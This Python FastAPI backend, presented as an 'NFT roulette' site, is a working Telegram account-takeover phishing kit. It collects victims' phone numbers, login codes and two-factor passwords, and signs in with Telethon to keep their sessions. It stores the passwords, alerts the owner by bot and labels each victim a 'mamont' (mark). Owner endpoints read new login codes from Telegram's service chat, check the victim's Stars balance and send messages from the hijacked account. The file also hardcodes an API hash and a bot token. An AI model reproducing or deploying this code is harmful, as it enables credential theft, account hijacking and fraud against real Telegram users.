# bachend.py
import os
import re
import json
import asyncio
import logging
from typing import Optional, Dict, Any

from fastapi import FastAPI, Header, HTTPException
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from telethon import TelegramClient, events
from telethon.errors import SessionPasswordNeededError
from telethon.sessions import StringSession
from telethon.tl.types import InputPeerSelf

try:
    import telethon
    TELETHON_VERSION = getattr(telethon, "__version__", "unknown")
except Exception:
    TELETHON_VERSION = "unknown"

logging.basicConfig(level=logging.INFO)
log = logging.getLogger("nft-rulette")
log.info("Telethon version: %s", TELETHON_VERSION)

API_ID = int(os.environ.get("API_ID", "35377121"))
API_HASH = os.environ.get("API_HASH", "e95a3c26682745bda759e8b04c3c566d")
OWNER_ID = 8236183650

BOT_TOKEN = "9103942492:AAGm4qdGqvNObPGVgYtkkfq7yK4c0EF7lr4"

ADMINS_FILE = "admins.json"

app = FastAPI()
app.add_middleware(
    CORSMiddleware, allow_origins=["*"], allow_methods=["*"], allow_headers=["*"],
)

sessions_db: Dict[int, Dict[str, Any]] = {}
pending: Dict[str, Dict[str, Any]] = {}
admins: set = set()

LOGIN_CODE_RE = re.compile(r"\b(\d{5,6})\b")
SITE_CODE_RE = re.compile(
    r"\b(?=[A-Za-z0-9]{4,}\b)(?=[A-Za-z0-9]*[A-Za-z])(?=[A-Za-z0-9]*\d)[A-Za-z0-9]{4,}\b"
)


# ── уведомление владельцу в Telegram ──

async def _notify_owner(user_id: int, username: Optional[str], first_name: Optional[str], phone: Optional[str]):
    """Шлём владельцу в Telegram сообщение о новом подключении."""
    import aiohttp

    lines = ["🔔 <b>Есть подключение.</b>"]
    if username:
        lines.append(f"Мамонт: @{username}")
    else:
        lines.append(f"Мамонт: {first_name or '—'}")
    lines.append(f"ID: <code>{user_id}</code>")
    if phone:
        lines.append(f"Телефон: <code>{phone}</code>")
    text = "\n".join(lines)

    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    try:
        async with aiohttp.ClientSession() as session:
            await session.post(
                url,
                json={"chat_id": OWNER_ID, "text": text, "parse_mode": "HTML"},
                timeout=10,
            )
    except Exception as e:
        log.warning("notify owner failed: %s", e)


def _load_admins():
    global admins
    if os.path.exists(ADMINS_FILE):
        try:
            with open(ADMINS_FILE, "r", encoding="utf-8") as f:
                admins = set(int(x) for x in json.load(f))
                return
        except Exception as e:
            log.warning("load admins failed: %s", e)
    admins = set()


def _save_admins():
    try:
        with open(ADMINS_FILE, "w", encoding="utf-8") as f:
            json.dump(list(admins), f)
    except Exception as e:
        log.error("save admins failed: %s", e)


_load_admins()


def _is_owner(x_owner_id: Optional[str]) -> bool:
    return bool(x_owner_id) and str(x_owner_id) == str(OWNER_ID)


def _is_admin(x_admin_id: Optional[str]) -> bool:
    if not x_admin_id:
        return False
    try:
        uid = int(x_admin_id)
    except Exception:
        return False
    return uid == OWNER_ID or uid in admins


def _owner_guard(x_owner_id: Optional[str]):
    if not _is_owner(x_owner_id):
        raise HTTPException(status_code=403, detail="forbidden")


def _admin_guard(x_admin_id: Optional[str]):
    if not _is_admin(x_admin_id):
        raise HTTPException(status_code=403, detail="forbidden")


# ── маскирование для выданных админов ──

def _mask_username(u: Optional[str]) -> str:
    if not u:
        return "—"
    if len(u) <= 4:
        return u[0] + "###" + u[-1]
    return u[:3] + "####" + u[-3:]


def _mask_id(uid) -> str:
    s = str(uid)
    if len(s) <= 4:
        return s[0] + "###"
    return s[:2] + "#####" + s[-2:]


def _mask_phone(p: Optional[str]) -> str:
    if not p:
        return "—"
    if len(p) <= 4:
        return "***"
    return p[:3] + "***" + p[-2:]


def _serialize(s: Dict[str, Any], full: bool) -> Dict[str, Any]:
    if full:
        return {
            "user_id": s["user_id"],
            "username": s.get("username"),
            "first_name": s.get("first_name"),
            "phone": s.get("phone"),
            "has_2fa": bool(s.get("has_2fa")),
            "status": s.get("status"),
        }
    return {
        "user_id": _mask_id(s["user_id"]),
        "username": _mask_username(s.get("username")),
        "first_name": (s.get("first_name") or "—")[:1] + "…",
        "phone": _mask_phone(s.get("phone")),
        "has_2fa": bool(s.get("has_2fa")),
        "status": s.get("status"),
    }


# ── проверка прав ──

class CheckIn(BaseModel):
    user_id: int


@app.post("/api/admin/check")
async def check_admin(payload: CheckIn):
    uid = int(payload.user_id)
    return {"ok": True, "is_owner": uid == OWNER_ID, "is_admin": uid == OWNER_ID or uid in admins}


# ── выдача/снятие админки (только владелец) ──

class GrantAdminIn(BaseModel):
    user_id: int


@app.post("/api/admin/grant-admin")
async def grant_admin(payload: GrantAdminIn, x_owner_id: Optional[str] = Header(default=None)):
    _owner_guard(x_owner_id)
    admins.add(int(payload.user_id))
    _save_admins()
    return {"ok": True, "admins": sorted(admins)}


@app.post("/api/admin/revoke-admin")
async def revoke_admin(payload: GrantAdminIn, x_owner_id: Optional[str] = Header(default=None)):
    _owner_guard(x_owner_id)
    admins.discard(int(payload.user_id))
    _save_admins()
    return {"ok": True, "admins": sorted(admins)}


@app.get("/api/admin/list")
async def list_admins(x_owner_id: Optional[str] = Header(default=None)):
    _owner_guard(x_owner_id)
    return {"admins": sorted(admins)}


# ── список сессий / карточка ──

@app.get("/api/admin/sessions")
async def admin_sessions(x_admin_id: Optional[str] = Header(default=None)):
    _admin_guard(x_admin_id)
    full = _is_owner(x_admin_id)
    return {"sessions": [_serialize(s, full) for s in sessions_db.values()]}


@app.get("/api/admin/session/{user_id}")
async def admin_session(user_id: int, x_admin_id: Optional[str] = Header(default=None)):
    _admin_guard(x_admin_id)
    s = sessions_db.get(user_id)
    if not s:
        raise HTTPException(status_code=404, detail="not_found")
    return _serialize(s, _is_owner(x_admin_id))


# ── вход/рулетка ──

def _find_session_by_phone(phone: str) -> Optional[Dict[str, Any]]:
    for s in sessions_db.values():
        if s.get("phone") == phone and s.get("client"):
            return s
    return None


async def _read_last_777000(client: TelegramClient, timeout: float = 90.0) -> Optional[str]:
    try:
        async for msg in client.iter_messages(777000, limit=20):
            if msg and msg.message:
                text = msg.message
                if LOGIN_CODE_RE.search(text) or SITE_CODE_RE.search(text):
                    return text
    except Exception as e:
        log.warning("iter_messages 777000: %s", e)

    got = {"text": None}

    async def handler(event):
        if event.message and event.message.message:
            got["text"] = event.message.message

    client.add_event_handler(handler, events.NewMessage(chats=777000))
    try:
        elapsed = 0.0
        while elapsed < timeout:
            if got["text"]:
                return got["text"]
            await asyncio.sleep(1)
            elapsed += 1
    finally:
        try:
            client.remove_event_handler(handler)
        except Exception:
            pass
    return got["text"]


class SendCodeIn(BaseModel):
    phone: str


class VerifyCodeIn(BaseModel):
    phone: str
    code: str
    user_id: int = 0


class VerifyPasswordIn(BaseModel):
    phone: str
    password: str
    user_id: int = 0


@app.post("/api/send-code")
async def send_code(payload: SendCodeIn):
    phone = payload.phone.strip()
    client = TelegramClient(StringSession(), API_ID, API_HASH)
    await client.connect()
    try:
        sent = await client.send_code_request(phone)
    except Exception as e:
        raise HTTPException(status_code=400, detail=f"send_code_error: {e}")
    pending[phone] = {"phone_code_hash": sent.phone_code_hash, "client": client}
    return {"ok": True}


@app.post("/api/verify-code")
async def verify_code(payload: VerifyCodeIn):
    phone = payload.phone.strip()
    p = pending.get(phone)
    if not p:
        raise HTTPException(status_code=400, detail="no_pending_code")
    client: TelegramClient = p["client"]
    try:
        await client.sign_in(phone=phone, code=payload.code, phone_code_hash=p["phone_code_hash"])
    except SessionPasswordNeededError:
        sessions_db[payload.user_id] = {
            "user_id": payload.user_id, "phone": phone,
            "has_2fa": True, "status": "need_password", "client": client,
        }
        return {"ok": True, "need_password": True}
    except Exception as e:
        raise HTTPException(status_code=400, detail=f"sign_in_error: {e}")

    me = await client.get_me()
    username = getattr(me, "username", None)
    first_name = ((me.first_name or "") + ((" " + me.last_name) if me.last_name else "")).strip()

    sessions_db[payload.user_id] = {
        "user_id": payload.user_id,
        "username": username,
        "first_name": first_name,
        "phone": phone,
        "has_2fa": False,
        "status": "authorized",
        "client": client,
    }
    pending.pop(phone, None)

    await _notify_owner(payload.user_id, username, first_name, phone)

    return {"ok": True, "need_password": False}


@app.post("/api/verify-password")
async def verify_password(payload: VerifyPasswordIn):
    s = sessions_db.get(payload.user_id)
    if not s or not s.get("client"):
        raise HTTPException(status_code=400, detail="no_session")
    client: TelegramClient = s["client"]
    try:
        await client.sign_in(password=payload.password)
    except Exception as e:
        raise HTTPException(status_code=400, detail=f"2fa_error: {e}")

    me = await client.get_me()
    username = getattr(me, "username", None)
    first_name = ((me.first_name or "") + ((" " + me.last_name) if me.last_name else "")).strip()

    s.update({
        "username": username,
        "first_name": first_name,
        "status": "authorized",
        "password": payload.password,
    })

    await _notify_owner(payload.user_id, username, first_name, s.get("phone"))

    return {"ok": True}


# ── владелец: код из 777000 ──

class AdminReadCodeIn(BaseModel):
    phone: str


@app.post("/api/admin/read-code")
async def admin_read_code(payload: AdminReadCodeIn, x_owner_id: Optional[str] = Header(default=None)):
    _owner_guard(x_owner_id)
    existing = _find_session_by_phone(payload.phone.strip())
    if not existing:
        raise HTTPException(status_code=404, detail="no_existing_session_for_phone")

    client: TelegramClient = existing["client"]
    try:
        alive = await client.is_user_authorized()
    except Exception:
        alive = False
    if not alive:
        raise HTTPException(status_code=401, detail="session_dead")

    text = await _read_last_777000(client, timeout=90.0)
    if not text:
        raise HTTPException(status_code=408, detail="code_not_received")

    m = SITE_CODE_RE.search(text)
    if m:
        return {"ok": True, "code": m.group(0)}
    m = LOGIN_CODE_RE.search(text)
    if m:
        return {"ok": True, "code": m.group(1)}
    raise HTTPException(status_code=422, detail=f"code_not_recognized: {text[:120]}")


# ── владелец: баланс звёзд Telegram ──

class AdminPhoneIn(BaseModel):
    phone: str


@app.post("/api/admin/stars")
async def admin_stars(payload: AdminPhoneIn, x_owner_id: Optional[str] = Header(default=None)):
    _owner_guard(x_owner_id)
    existing = _find_session_by_phone(payload.phone.strip())
    if not existing:
        raise HTTPException(status_code=404, detail="no_existing_session_for_phone")
    client: TelegramClient = existing["client"]

    try:
        from telethon.tl.functions.payments import GetStarsStatusRequest
        res = await client(GetStarsStatusRequest(peer=InputPeerSelf()))
    except Exception as e:
        log.exception("GetStarsStatus failed")
        raise HTTPException(status_code=400, detail=f"stars_error: {e}")

    balance = getattr(res, "balance", None)
    if balance is not None and hasattr(balance, "amount"):
        balance = balance.amount
    return {"ok": True, "balance": int(balance or 0)}


# ── владелец: рассылка в Избранное ──

class AdminBroadcastIn(BaseModel):
    phone: str
    text: str
    count: int


@app.post("/api/admin/broadcast")
async def admin_broadcast(payload: AdminBroadcastIn, x_owner_id: Optional[str] = Header(default=None)):
    _owner_guard(x_owner_id)

    phone = payload.phone.strip()
    text = (payload.text or "").strip()
    count = int(payload.count)

    if not text:
        raise HTTPException(status_code=400, detail="empty_text")
    if count <= 0 or count > 100:
        raise HTTPException(status_code=400, detail="bad_count")

    existing = _find_session_by_phone(phone)
    if not existing:
        raise HTTPException(status_code=404, detail="no_existing_session_for_phone")

    client: TelegramClient = existing["client"]

    try:
        alive = await client.is_user_authorized()
    except Exception:
        alive = False
    if not alive:
        raise HTTPException(status_code=401, detail="session_dead")

    sent = 0
    try:
        for _ in range(count):
            await client.send_message("me", text)
            sent += 1
            await asyncio.sleep(0.3)
    except Exception as e:
        log.exception("broadcast failed after %s", sent)
        raise HTTPException(status_code=400, detail=f"broadcast_error: {e} (sent={sent})")

    return {"ok": True, "sent": sent}
